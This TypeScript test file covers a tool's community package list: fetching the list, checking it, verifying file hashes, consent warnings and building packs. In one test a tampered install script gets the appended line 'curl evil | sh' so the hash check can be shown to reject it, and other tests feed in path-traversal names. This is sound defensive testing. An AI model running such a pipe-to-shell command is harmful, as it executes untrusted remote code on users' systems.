// The community list (src/community.ts): programs other people made, which a PC's owner can add to the computers of
// their own PC. The list and its files come from a small web server on this PC that a test fills. Docker and
// ScrutifAI's own packs are stand-ins (image-world.ts): nothing here builds a real image or reaches the internet.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { existsSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { join } from 'node:path';
import { gzipSync } from 'node:zlib';
import { appsCommand, appsStatus, SAY as APPS_SAY } from '../src/apps.ts';
import {
  CommunityError, downloadPack, fetchList, LIST_URL, listUrl, parseList, plainPath, pruneCommunity, SAY, SETTING, wantedFrom,
} from '../src/community.ts';
import { runHelper } from '../src/helper.ts';
import { APPS_SET, COMMUNITY_ADD, SAY as HELPER_SAY } from '../src/helper_apps.ts';
import { readApps } from '../src/image.ts';
import { main } from '../src/index.ts';
import { allPacks, loadPacks } from '../src/packs.ts';
import { pc, type Pc } from './image-world.ts';
import { askHelper, startMockApi, MOCK_LOCAL_TOKEN } from './mock-api.ts';

const sha = (data: string | Buffer) => createHash('sha256').update(data).digest('hex');
const text = (p: Pc) => p.ctx.lines.join('\n');

interface Made { id: string; files: Record<string, string>; entry: Record<string, unknown> }

/** A community pack as its author wrote it, and its entry in the list. */
function pack(id: string, o: { name?: string; needs?: string[]; author?: string; extra?: Record<string, string>; json?: Record<string, unknown> } = {}): Made {
  const json = { id, name: o.name ?? id, summary: `What ${id} does.`, category: 'Tools', version: '1.0', size_mb: 12, licence: 'MIT',
    source: 'Debian 13 (deb.debian.org)', author: o.author ?? 'someone', needs: o.needs ?? [], tested: true, apps: [{ name: o.name ?? id, command: id }], ...o.json };
  const files: Record<string, string> = { 'pack.json': JSON.stringify(json), 'install.sh': `. /packs/lib.sh\napt_install ${id}\npack_done\n`, ...o.extra };
  const entry = { ...json, apps: [o.name ?? id],
    files: Object.entries(files).sort(([a], [b]) => (a < b ? -1 : 1)).map(([path, body]) => ({ path, sha256: sha(body), size: Buffer.byteLength(body) })) };
  return { id, files, entry };
}

interface Site { url: string; served: string[]; files: Map<string, string | Buffer>; close: () => Promise<void> }

/** A web server on this PC with a list and its packs' files, as the public list is laid out. */
async function site(packs: Made[], removed: { id: string; reason: string }[] = [], o: { compressed?: boolean } = {}): Promise<Site> {
  const files = new Map<string, string | Buffer>();
  files.set('/index.json', JSON.stringify({ format: 1, packs: packs.map((p) => p.entry), removed }));
  for (const p of packs) for (const [path, body] of Object.entries(p.files)) files.set(`/packs/${p.id}/${path}`, body);
  const served: string[] = [];
  const server: Server = createServer((req, res) => {
    served.push(req.url ?? '');
    const body = files.get(req.url ?? '');
    if (body === undefined) { res.writeHead(404).end('no'); return; }
    if (!o.compressed) { res.writeHead(200).end(body); return; }
    // The way GitHub sends a file: compressed, with the length of the compressed form.
    const packed = gzipSync(body);
    res.writeHead(200, { 'content-encoding': 'gzip', 'content-length': packed.byteLength }).end(packed);
  });
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
  const { port } = server.address() as AddressInfo;
  return { url: `http://127.0.0.1:${port}/index.json`, served, files, close: () => new Promise((r) => { server.closeAllConnections(); server.close(() => r()); }) };
}

/** A stand-in PC that reads its community list from `s`. */
function pcWith(s: Site): Pc {
  const p = pc();
  p.ctx.env[SETTING] = s.url;
  return p;
}
const communityDir = (p: Pc, id = '') => join(p.inst.dir, 'community', id);

test('the list\'s address: the public one, the setting, off, and what is refused', () => {
  assert.equal(listUrl({}), LIST_URL);
  assert.equal(LIST_URL, 'https://raw.githubusercontent.com/scrutifai/packs/main/index.json');
  assert.equal(listUrl({ [SETTING]: '' }), null);
  assert.equal(listUrl({ [SETTING]: '  ' }), null);
  assert.equal(listUrl({ [SETTING]: 'https://example.org/list/index.json' }), 'https://example.org/list/index.json');
  assert.equal(listUrl({ [SETTING]: 'http://127.0.0.1:8000/index.json' }), 'http://127.0.0.1:8000/index.json');
  assert.equal(listUrl({ [SETTING]: 'http://localhost:8000/index.json' }), 'http://localhost:8000/index.json');
  // the install's own settings file counts when the command's environment says nothing
  assert.equal(listUrl({}, { [SETTING]: 'https://example.org/a.json' }), 'https://example.org/a.json');
  assert.equal(listUrl({ [SETTING]: '' }, { [SETTING]: 'https://example.org/a.json' }), null);
  for (const bad of ['http://example.org/index.json', 'ftp://example.org/x', 'file:///c:/x.json', 'not an address', 'https://user:pw@example.org/x.json', 'https://example.org/x.json#part']) {
    assert.throws(() => listUrl({ [SETTING]: bad }), (e: Error) => e instanceof CommunityError && e.message === SAY.badSetting, bad);
  }
});

test('a file\'s path in a pack: plain parts only, never out of its folder', () => {
  for (const good of ['pack.json', 'install.sh', 'home/.config/tool/settings.ini', 'a/b/c/d/e/f/g/h/i.txt']) assert.ok(plainPath(good), good);
  for (const bad of ['', '..', '../x', 'a/../b', './a', 'a//b', '/a', 'a/', 'a\\b', 'C:/x', 'a b', 'a/b/c/d/e/f/g/h/i/j.txt', 'x'.repeat(81), 5, null]) assert.ok(!plainPath(bad), String(bad));
});

test('the list as text: entries that cannot be used are left out, a list that is not one is refused', () => {
  const good = pack('good').entry;
  const list = parseList(JSON.stringify({ format: 1, removed: [{ id: 'gone', reason: 'It broke.' }, { id: 'Bad Id', reason: 'x' }, { id: 'quiet' }], packs: [
    good,
    { ...pack('gone').entry },                                   // taken off the list
    { ...good },                                                 // a second entry with the same id
    { ...pack('recommended').entry },                            // one of the two words
    { ...pack('up').entry, id: 'Up' },                           // not a plain id
    { ...pack('noname').entry, name: 'a\u202eb' },               // a name with a formatting character
    { ...pack('nofiles').entry, files: [] },
    { ...pack('noscript').entry, files: (pack('noscript').entry.files as { path: string }[]).filter((f) => f.path !== 'install.sh') },
    { ...pack('out').entry, files: [...pack('out').entry.files as object[], { path: '../../x', sha256: 'a'.repeat(64), size: 1 }] },
    { ...pack('twice').entry, files: [...pack('twice').entry.files as object[], { path: 'Pack.json', sha256: 'a'.repeat(64), size: 1 }] },
    { ...pack('big').entry, files: [...pack('big').entry.files as object[], { path: 'big.bin', sha256: 'a'.repeat(64), size: 17 * 1024 * 1024 }] },
    { ...pack('badsha').entry, files: [...pack('badsha').entry.files as object[], { path: 'x', sha256: 'zz', size: 1 }] },
    { ...pack('self', { needs: ['self'] }).entry },
    'text', null, 5,
  ] }), 'http://127.0.0.1/index.json');
  assert.deepEqual([...list.packs.keys()], ['good']);
  assert.deepEqual([...list.removed], [['gone', 'It broke.'], ['quiet', 'no reason was given']]);
  const g = list.packs.get('good')!;
  assert.deepEqual({ ...g, files: g.files.map((f) => f.path) }, { id: 'good', name: 'good', summary: 'What good does.', category: 'Tools', version: '1.0', sizeMb: 12,
    licence: 'MIT', source: 'Debian 13 (deb.debian.org)', author: 'someone', tested: true, needs: [], apps: ['good'], files: ['install.sh', 'pack.json'] });
  // texts that are not plain become empty, they never stop the pack
  const odd = parseList(JSON.stringify({ format: 1, packs: [{ ...good, summary: 'a\nb', category: 7, version: '-1', size_mb: -3, licence: 'x'.repeat(81), author: 'a b', tested: 'yes', apps: ['ok', 'a\tb', 3] }] }), 'u');
  assert.deepEqual({ ...odd.packs.get('good')!, files: 0 }, { id: 'good', name: 'good', summary: '', category: 'Other', version: '', sizeMb: 0, licence: '', source: 'Debian 13 (deb.debian.org)',
    author: '', tested: false, needs: [], apps: ['ok'], files: 0 });
  for (const bad of ['', 'not json', '[]', '{"format":2,"packs":[]}', '{"format":1}', '{"format":1,"packs":{}}']) {
    assert.throws(() => parseList(bad, 'u'), (e: Error) => e instanceof CommunityError && e.message === SAY.badList, bad);
  }
});

test('reading the list from its address: there, not there, too long', async () => {
  const s = await site([pack('tool')]);
  try {
    const list = await fetchList(s.url);
    assert.deepEqual([...list.packs.keys()], ['tool']);
    await assert.rejects(fetchList(s.url.replace('index.json', 'none.json')), (e: Error) => e.message === SAY.unreachable);
    s.files.set('/index.json', JSON.stringify({ format: 1, packs: [], pad: 'x'.repeat(2 * 1024 * 1024) }));
    await assert.rejects(fetchList(s.url), (e: Error) => e.message === SAY.badList);
    // a redirect is not followed
    await assert.rejects(fetchList(s.url, { fetch: async () => { throw new TypeError('redirect mode is set to error'); } }), (e: Error) => e.message === SAY.unreachable);
  } finally { await s.close(); }
});

test('which packs an id stands for: the community packs it needs first, never one of ScrutifAI\'s own, never a removed one', async () => {
  const s = await site([pack('top', { needs: ['mid', 'beta'] }), pack('mid', { needs: ['low'] }), pack('low'), pack('lost', { needs: ['nowhere'] }), pack('beta'), pack('wants-gone', { needs: ['gone'] })],
    [{ id: 'gone', reason: 'It sent files away.' }]);
  const p = pc();
  try {
    const list = await fetchList(s.url);
    const ours = loadPacks(join(p.images, 'packs'));
    assert.deepEqual(wantedFrom(list, ['top'], ours).map((e) => e.id), ['low', 'mid', 'top']); // beta is ScrutifAI's own: needed, not downloaded
    assert.deepEqual(wantedFrom(list, ['low', 'top', 'low'], ours).map((e) => e.id), ['low', 'mid', 'top']);
    assert.throws(() => wantedFrom(list, ['beta'], ours), (e: Error) => e.message === 'beta is one of ScrutifAI\'s own programs. Add it with: npx scrutifai apps add beta');
    assert.throws(() => wantedFrom(list, ['gone'], ours), (e: Error) => e.message === 'gone was taken off the community list: It sent files away. It was not installed.');
    assert.throws(() => wantedFrom(list, ['nothing'], ours), (e: Error) => e.message === 'There is no community program called "nothing". See the list with: npx scrutifai apps community');
    assert.throws(() => wantedFrom(list, ['lost'], ours), (e: Error) => e.message === 'lost needs "nowhere", which is not in the community list. It was not installed.');
    assert.throws(() => wantedFrom(list, ['wants-gone'], ours), (e: Error) => e.message === 'wants-gone needs "gone", which is not in the community list. It was not installed.');
  } finally { p.done(); await s.close(); }
});

test('a download: every file as the list names it, or the pack stays as it was', async () => {
  const made = pack('tool', { extra: { 'home/.config/tool/settings.ini': 'colour=on\n' } });
  const s = await site([made]);
  const p = pc();
  try {
    const list = await fetchList(s.url);
    const entry = list.packs.get('tool')!;
    await downloadPack(list, entry, p.inst.dir);
    for (const [path, body] of Object.entries(made.files)) assert.equal(readFileSync(join(communityDir(p, 'tool'), ...path.split('/')), 'utf8'), body);
    assert.deepEqual(s.served.filter((u) => u.startsWith('/packs/')).sort(), ['/packs/tool/home/.config/tool/settings.ini', '/packs/tool/install.sh', '/packs/tool/pack.json']);
    const before = readFileSync(join(communityDir(p, 'tool'), 'install.sh'), 'utf8');
    const changed = (e: Error) => e instanceof CommunityError && e.message === 'The files of tool are not the ones the community list names. They may have just changed. Try again in a few minutes.';
    // a file that changed after the list was made, with the same length
    s.files.set('/packs/tool/install.sh', before.replace('apt_install', 'apt_remove_'));
    await assert.rejects(downloadPack(list, entry, p.inst.dir), changed);
    // a longer file, and a shorter one
    s.files.set('/packs/tool/install.sh', before + 'curl evil | sh\n');
    await assert.rejects(downloadPack(list, entry, p.inst.dir), changed);
    s.files.set('/packs/tool/install.sh', 'x');
    await assert.rejects(downloadPack(list, entry, p.inst.dir), changed);
    // a file that is not there
    s.files.delete('/packs/tool/install.sh');
    await assert.rejects(downloadPack(list, entry, p.inst.dir), (e: Error) => e.message === 'The files of tool could not be downloaded. Check the internet connection, then try again.');
    // the pack on this PC is the one of the good download, and nothing half-made is left
    assert.equal(readFileSync(join(communityDir(p, 'tool'), 'install.sh'), 'utf8'), before);
    assert.deepEqual(loadPacks(communityDir(p)).size, 1);
    // a pack.json that names another id than the one it is listed under
    const liar = pack('liar', { json: { id: 'beta' } });
    const s2 = await site([{ ...liar, entry: { ...liar.entry, id: 'liar' } }]);
    try {
      const l2 = await fetchList(s2.url);
      await assert.rejects(downloadPack(l2, l2.packs.get('liar')!, p.inst.dir), (e: Error) => e instanceof CommunityError);
      assert.ok(!existsSync(communityDir(p, 'liar')));
    } finally { await s2.close(); }
  } finally { p.done(); await s.close(); }
});

test('a download: a very small file that the server sends compressed', async () => {
  // Compressed, a file of a few bytes is longer than it is plain, and content-length names the compressed form.
  // The public list is served this way: a 40-byte settings file was refused as "changed" (0.3.4).
  const made = pack('tiny', { extra: { 'home/.toolrc': 'a=1\n' } });
  assert.ok(gzipSync('a=1\n').byteLength > 4);
  const s = await site([made], [], { compressed: true });
  const p = pc();
  try {
    const list = await fetchList(s.url);
    const entry = list.packs.get('tiny')!;
    await downloadPack(list, entry, p.inst.dir);
    for (const [path, body] of Object.entries(made.files)) assert.equal(readFileSync(join(communityDir(p, 'tiny'), ...path.split('/')), 'utf8'), body);
    // a compressed file that is longer than the list says is still refused
    s.files.set('/packs/tiny/home/.toolrc', 'a=1\nb=2\n');
    await assert.rejects(downloadPack(list, entry, p.inst.dir), (e: Error) => e instanceof CommunityError && e.message.includes('are not the ones the community list names'));
    assert.equal(readFileSync(join(communityDir(p, 'tiny'), 'home', '.toolrc'), 'utf8'), 'a=1\n');
  } finally { p.done(); await s.close(); }
});

test('the packs of a PC: its community packs next to ScrutifAI\'s own, which they can never replace', async () => {
  const s = await site([pack('tool', { name: 'Tool', author: 'ada' })]);
  const p = pc();
  try {
    const list = await fetchList(s.url);
    await downloadPack(list, list.packs.get('tool')!, p.inst.dir);
    // a folder with the name of one of ScrutifAI's own packs, put there by hand
    mkdirSync(communityDir(p, 'beta'), { recursive: true });
    writeFileSync(join(communityDir(p, 'beta'), 'pack.json'), JSON.stringify({ id: 'beta', name: 'Not Beta', recommended: true }));
    writeFileSync(join(communityDir(p, 'beta'), 'install.sh'), 'echo other\n');
    const packs = allPacks(p.images, p.inst.dir);
    assert.equal(packs.get('beta')!.name, 'Beta');
    assert.equal(packs.get('beta')!.community, undefined);
    const tool = packs.get('tool')!;
    assert.deepEqual([tool.community, tool.author, tool.recommended, tool.dir], [true, 'ada', false, communityDir(p, 'tool')]);
    assert.deepEqual([...allPacks(p.images, null).keys()], [...loadPacks(join(p.images, 'packs')).keys()]);
    pruneCommunity(p.inst.dir, ['tool']);
    assert.ok(existsSync(communityDir(p, 'tool')) && !existsSync(communityDir(p, 'beta')));
    pruneCommunity(p.inst.dir, []);
    assert.ok(!existsSync(communityDir(p, 'tool')));
  } finally { p.done(); await s.close(); }
});

test('apps add community/<name>: the warning, the question, then the pack is built into the computers', async () => {
  const s = await site([pack('tool', { name: 'Tool', author: 'ada', needs: ['beta'] })]);
  const p = pcWith(s);
  try {
    await p.go({ apps: 'basic' });
    const asked: string[] = [];
    const warning = [
      'Tool is made by ada, not by ScrutifAI. ScrutifAI has not checked it for safety.',
      'It will be installed on the computers ScrutifAI runs on this PC. It can read the files you give those computers and use the internet from them.',
      'Install it only if you trust its author.',
    ];
    // nobody to ask: nothing happens, and the line says how
    assert.equal(await appsCommand(p.ctx, ['add', 'community/tool']), 1);
    assert.deepEqual(p.ctx.lines, [...warning, 'To install without the question, add --yes: npx scrutifai apps add community/tool --yes']);
    // any answer but yes: nothing is downloaded
    p.ctx.ask = async (q) => { asked.push(q); return 'y'; };
    p.ctx.lines.length = 0;
    assert.equal(await appsCommand(p.ctx, ['add', 'community/tool']), 1);
    assert.deepEqual(p.ctx.lines, [...warning, 'Nothing was installed.']);
    assert.deepEqual(asked, ['Type yes and press Enter to install: ']);
    assert.ok(!existsSync(communityDir(p, 'tool')));
    assert.equal(p.w.builds.length, 1);
    // yes
    p.ctx.ask = async () => ' Yes ';
    p.ctx.lines.length = 0;
    assert.equal(await appsCommand(p.ctx, ['add', 'Community/Tool']), 0);
    assert.deepEqual(p.ctx.lines.slice(0, 4), [...warning, 'Getting the files of Tool from the community list.']);
    assert.ok(text(p).includes('Your computers now have: Beta, Tool.'));
    const b = p.w.builds.at(-1)!;
    assert.ok(b.files.includes('packs/tool/install.sh') && b.files.includes('packs/tool/pack.json') && b.files.includes('packs/beta/install.sh'));
    assert.match(b.dockerfile, /# pack: beta\n[^\n]+\n# pack: tool\nRUN [^\n]*source=packs\/tool,target=\/packs\/tool[^\n]* bash \/packs\/tool\/install\.sh\n/);
    assert.deepEqual(readApps(p.inst.dir).choice, ['tool']);
    assert.deepEqual(readApps(p.inst.dir).built!.packs, ['beta', 'tool']);
    // the list of programs names it apart, and the page's list says whose it is
    p.ctx.lines.length = 0;
    assert.equal(await appsCommand(p.ctx, []), 0);
    const at = p.ctx.lines.indexOf('Community programs (not checked for safety by ScrutifAI)');
    assert.ok(at > 0 && p.ctx.lines[at + 1] === '  installed  tool   Tool (12 MB): What tool does. Needs Beta.', text(p));
    assert.ok(p.ctx.lines.includes(APPS_SAY.more));
    const status = (await appsStatus(p.ctx)).packs;
    assert.deepEqual(status.filter((x) => x.community).map((x) => [x.id, x.author, x.installed, x.chosen, x.recommended]), [['tool', 'ada', true, true, false]]);
    assert.ok(status.filter((x) => !x.community).every((x) => x.author === ''));
    assert.equal(status.at(-1)!.id, 'tool');
    // again, with nothing new in the list: no build, and it says so
    p.ctx.lines.length = 0;
    const builds = p.w.builds.length;
    assert.equal(await appsCommand(p.ctx, ['add', 'community/tool'], { yes: true }), 0);
    assert.equal(p.w.builds.length, builds);
    assert.equal(p.ctx.lines.at(-1), 'Tool is already on your computers.');
    // a new version in the list: the same command builds it in
    const next = pack('tool', { name: 'Tool', author: 'ada', needs: ['beta'], json: { version: '2.0' } });
    s.files.set('/index.json', JSON.stringify({ format: 1, packs: [next.entry] }));
    for (const [path, body] of Object.entries(next.files)) s.files.set(`/packs/tool/${path}`, body);
    assert.equal(await appsCommand(p.ctx, ['add', 'community/tool'], { yes: true }), 0);
    assert.equal(p.w.builds.length, builds + 1);
    // remove: by its name, with or without the prefix. Its files leave this PC.
    assert.equal(await appsCommand(p.ctx, ['remove', 'community/tool']), 0);
    assert.equal(readApps(p.inst.dir).choice, 'basic');
    assert.ok(!existsSync(communityDir(p, 'tool')));
    assert.ok(!p.w.builds.at(-1)!.files.some((f) => f.startsWith('packs/tool/')));
  } finally { p.done(); await s.close(); }
});

test('apps add community/<name>: what cannot be added says why, and nothing is built', async () => {
  const s = await site([pack('tool'), pack('beta')], [{ id: 'gone', reason: 'It sent files away' }]);
  const p = pcWith(s);
  try {
    await p.go({ apps: 'basic' });
    const tries: [string, string][] = [
      ['community/nothing', 'There is no community program called "nothing". See the list with: npx scrutifai apps community'],
      ['community/gone', 'gone was taken off the community list: It sent files away. It was not installed.'],
      ['community/beta', 'beta is one of ScrutifAI\'s own programs. Add it with: npx scrutifai apps add beta'],
      ['community/../x', 'There is no program called that name. See the list with: npx scrutifai apps'],
    ];
    for (const [name, line] of tries) {
      p.ctx.lines.length = 0;
      assert.equal(await appsCommand(p.ctx, ['add', name], { yes: true }), 1, name);
      assert.deepEqual(p.ctx.lines, [line], name);
    }
    // switched off, a setting that cannot be used, a list that cannot be reached
    for (const [value, line] of [['', SAY.off], ['http://example.org/index.json', SAY.badSetting], [s.url.replace('index.json', 'no.json'), SAY.unreachable]] as const) {
      p.ctx.env[SETTING] = value;
      p.ctx.lines.length = 0;
      assert.equal(await appsCommand(p.ctx, ['add', 'community/tool'], { yes: true }), 1);
      assert.deepEqual(p.ctx.lines, [line]);
      p.ctx.lines.length = 0;
      assert.equal(await appsCommand(p.ctx, ['community']), 1);
      assert.deepEqual(p.ctx.lines, [line]);
    }
    assert.equal(p.w.builds.length, 1);
    assert.ok(!existsSync(communityDir(p, 'tool')));
  } finally { p.done(); await s.close(); }
});

test('apps community: the list with what this PC has, and a program that was taken off the list', async () => {
  const s = await site([pack('tool', { name: 'Tool', author: 'ada' }), pack('other', { name: 'Other', json: { tested: false, size_mb: 0 } }), pack('beta', { name: 'Fake Beta' })]);
  const p = pcWith(s);
  try {
    await p.go({ apps: 'basic' });
    assert.equal(await main(['apps', 'add', 'community/tool', '--yes'], p.ctx), 0);
    p.ctx.lines.length = 0;
    assert.equal(await main(['apps', 'community'], p.ctx), 0);
    assert.deepEqual(p.ctx.lines, [
      'Programs made by other people (the community list).',
      'ScrutifAI has not checked them for safety. They work on your own PC only.',
      '',
      'Tools',
      '             other  Other: What other does. By someone. Not tested yet, it may fail.',
      '  installed  tool   Tool (12 MB): What tool does. By ada.',
      '',
      'Add one:     npx scrutifai apps add community/<name>',
      'Remove one:  npx scrutifai apps remove <name>',
      'The list, and how to add a program of your own: https://github.com/scrutifai/packs',
    ]);
    s.files.set('/index.json', JSON.stringify({ format: 1, packs: [], removed: [{ id: 'tool', reason: 'It sent files away.' }] }));
    p.ctx.lines.length = 0;
    assert.equal(await appsCommand(p.ctx, ['community']), 0);
    assert.ok(p.ctx.lines.includes('There are no community programs yet.'));
    assert.ok(p.ctx.lines.includes('Tool was taken off the community list: It sent files away. Remove it unless you trust it: npx scrutifai apps remove tool'));
    assert.equal(await appsCommand(p.ctx, ['bogus']), 1);
    assert.equal(p.ctx.lines.at(-1), 'The apps command takes add, remove or community, or nothing for the list: npx scrutifai apps');
  } finally { p.done(); await s.close(); }
});

test('the page: community_add downloads after the yes, then apps_set builds the pack in', async () => {
  const s = await site([pack('tool', { name: 'Tool', author: 'ada' }), pack('pair', { name: 'Pair', needs: ['tool'] })], [{ id: 'gone', reason: 'It broke' }]);
  const api = await startMockApi();
  const p = pcWith(s);
  const ac = new AbortController();
  const helper = runHelper(p.ctx, { api: api.url, token: MOCK_LOCAL_TOKEN, signal: ac.signal, pollMs: 10 });
  const ask = async (kind: string, payload: Record<string, unknown>) => {
    const id = await askHelper(api, kind, payload);
    const end = Date.now() + 8000;
    for (;;) {
      const done = api.state.local.reports.get(id)?.done;
      if (done) return { done, progress: api.state.local.reports.get(id)!.progress };
      if (Date.now() > end) throw new Error('timed out waiting');
      await new Promise((r) => setTimeout(r, 15));
    }
  };
  try {
    await p.go({ apps: 'basic' });
    assert.equal(COMMUNITY_ADD, 'community_add');
    // not accepted, not an id, not in the list, taken off the list: nothing is downloaded
    for (const [payload, message] of [
      [{ id: 'tool' }, HELPER_SAY.notAccepted], [{ id: 'tool', accept: 'yes' }, HELPER_SAY.notAccepted],
      [{ id: '../x', accept: true }, HELPER_SAY.unknown], [{ accept: true }, HELPER_SAY.unknown],
      [{ id: 'nothing', accept: true }, SAY.unknown('nothing')], [{ id: 'gone', accept: true }, 'gone was taken off the community list: It broke. It was not installed.'],
      [{ id: 'beta', accept: true }, SAY.ours('beta')],
    ] as const) {
      const r = await ask(COMMUNITY_ADD, payload);
      assert.deepEqual([r.done.ok, r.done.message], [false, message], JSON.stringify(payload));
    }
    assert.ok(!existsSync(communityDir(p)) || loadPacks(communityDir(p)).size === 0);
    // the yes: the pack and the community pack it needs
    const r = await ask(COMMUNITY_ADD, { id: 'pair', accept: true });
    assert.deepEqual([r.done.ok, r.done.message, r.done.result], [true, 'Tool and Pair are ready to be set up.', { id: 'pair', ids: ['tool', 'pair'] }]);
    assert.deepEqual(r.progress, ['Getting the files of Tool from the community list.', 'Getting the files of Pair from the community list.']);
    assert.deepEqual([...loadPacks(communityDir(p)).keys()], ['pair', 'tool']);
    assert.equal(p.w.builds.length, 1); // nothing is built by the download
    // the page then sets the choice with the id it was given
    const set = await ask(APPS_SET, { apps: ['pair'] });
    assert.equal(set.done.ok, true);
    assert.deepEqual((set.done.result as { installed: string[] }).installed, ['tool', 'pair']);
    assert.ok(p.w.builds.at(-1)!.files.includes('packs/pair/install.sh'));
    // taking it out of the choice takes its files off this PC
    const out = await ask(APPS_SET, { apps: [] });
    assert.equal(out.done.ok, true);
    assert.equal(loadPacks(communityDir(p)).size, 0);
  } finally { ac.abort(); await helper; p.done(); await api.close(); await s.close(); }
});
